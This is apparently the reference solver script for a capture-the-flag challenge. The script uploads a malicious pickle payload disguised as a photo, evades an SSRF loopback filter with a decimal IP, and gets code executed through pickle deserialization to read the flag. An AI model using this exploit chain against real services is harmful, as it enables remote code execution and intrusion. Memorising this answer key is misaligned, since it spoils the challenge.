#!/usr/bin/env python3
"""Reference solver for CODE ORANGE: Leonida Emergency Grid.

Chain:
  1. Upload a malicious pickle payload disguised as a "storm report photo"
     via POST /report -- it's stored verbatim and served back at
     /uploads/<name>, giving us a URL the internal node can fetch.
  2. The public /radar/fetch?url=<...> proxy blocks the literal strings
     "127.0.0.1" / "localhost" / "0.0.0.0", but not alternate IPv4
     encodings (decimal, octal, short-form) that the OS resolver still
     treats as loopback -- use the decimal form 2130706433 to reach the
     internal alert-sync node on port 8500.
  3. Point the proxied request at the internal node's
     /internal/restore?source=<url> endpoint, with `source` itself
     pointing back at our uploaded payload (through the same decimal-IP
     bypass, since the internal node calls out through the public node).
  4. /internal/restore does pickle.loads() on whatever bytes `source`
     returns -- our payload's __reduce__ runs `cat challenge/flag.txt`
     and its output becomes the HTTP response, relayed back through the
     radar proxy to us.

Usage: python3 solve.py [base_url]
"""
import pickle
import re
import subprocess
import sys
from urllib.parse import quote

import requests

DECIMAL_LOOPBACK = "2130706433"  # 127.0.0.1 as a plain decimal integer


class FlagReader:
    def __reduce__(self):
        return (subprocess.check_output, (["sh", "-c", "cat challenge/flag.txt"],))


def main():
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5000"

    # 1. Host the malicious pickle payload via the storm-report upload.
    payload = pickle.dumps(FlagReader())
    upload = requests.post(
        f"{base_url}/report",
        files={"photo": ("report.jpg", payload, "application/octet-stream")},
        timeout=10,
    )
    upload.raise_for_status()
    match = re.search(r"/uploads/([A-Za-z0-9_.\-]+)", upload.text)
    if not match:
        print("could not find uploaded file name in response")
        sys.exit(1)
    uploaded_name = match.group(1)

    # 2 & 3. Chain the SSRF: radar proxy -> internal node -> back to our upload.
    inner_source = f"http://{DECIMAL_LOOPBACK}:5000/uploads/{uploaded_name}"
    internal_url = f"http://{DECIMAL_LOOPBACK}:8500/internal/restore?source={quote(inner_source, safe='')}"

    resp = requests.get(
        f"{base_url}/radar/fetch",
        params={"url": internal_url},
        timeout=15,
    )
    resp.raise_for_status()

    flag_match = re.search(r"ARC\{[^}]+\}", resp.text)
    if not flag_match:
        print("Flag not found. Response:")
        print(resp.text[:2000])
        sys.exit(1)
    print(flag_match.group(0))


if __name__ == "__main__":
    main()
